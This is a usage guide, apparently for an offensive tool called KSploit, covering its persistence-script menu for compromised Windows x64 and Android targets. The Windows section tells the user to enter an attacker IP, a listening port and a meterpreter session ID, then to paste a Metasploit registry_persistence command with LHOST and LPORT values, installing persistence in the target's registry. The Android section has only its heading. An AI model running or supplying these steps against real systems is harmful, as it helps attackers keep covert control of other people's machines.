# Persistence Scripts

- From the main menu, press `4` to craft persistence scripts for windows x64 or android targets.

- Press `enter` to continue

![KSploit Persistence Splash Screen](https://kdgwebsolutions.com/assets/img/persistence-splash.png)

You are presented with options:

| KSploit Persistence Menu Options: |
| ------------------ |
| 🖥️  1. Windows Persistence Script. |
| 🤖 2. Android Persistence Script. |
| 🚪 q. Quit to the main menu. |

Choose [Option 1](#Windows-x64-Persistence-Script) to craft a Windows x64 persistence script

Choose [Option 2](#Android-Persistence-Script) to craft an Android persistence script

## Windows x64 Persistence Script
- From the persistence menu, press `1` to craft a Windows x64 persistence script
- Enter the attacker ip address (probably in the "current adapter addresses" on your screen)

![KSploit Persistence Menu Windows x64 Persistence](https://kdgwebsolutions.com/assets/img/persistence-menu-1.png)

- Enter the target port, i.e. `4444` (the port the attacker machine is listening on)

![KSploit Persistence Menu Windows x64 Persistence Port](https://kdgwebsolutions.com/assets/img/persistence-menu-1-port.png)

- Enter the session id of the meterpreter session created by the target

![KSploit Persistence Menu Windows x64 Persistence Session](https://kdgwebsolutions.com/assets/img/persistence-menu-1-session.png)

- A persistence script will be generated with meterpreter commands for both current and older msfconsole versions

![KSploit Persistence Menu Windows x64 Persistence Generated](https://kdgwebsolutions.com/assets/img/persistence-menu-1-generated.png)


- Type (or copy/paste) the command related to your msfconsole version (everything highlighted in grey) at the meterpreter command prompt. i.e.: ` run exploit/windows/local/registry_persistence LHOST=10.0.2.15 LPORT=4444 SESSION=1 ` 
- If all goes well, you have installed persistence to the registry of the target windows machine.


## Android Persistence Script
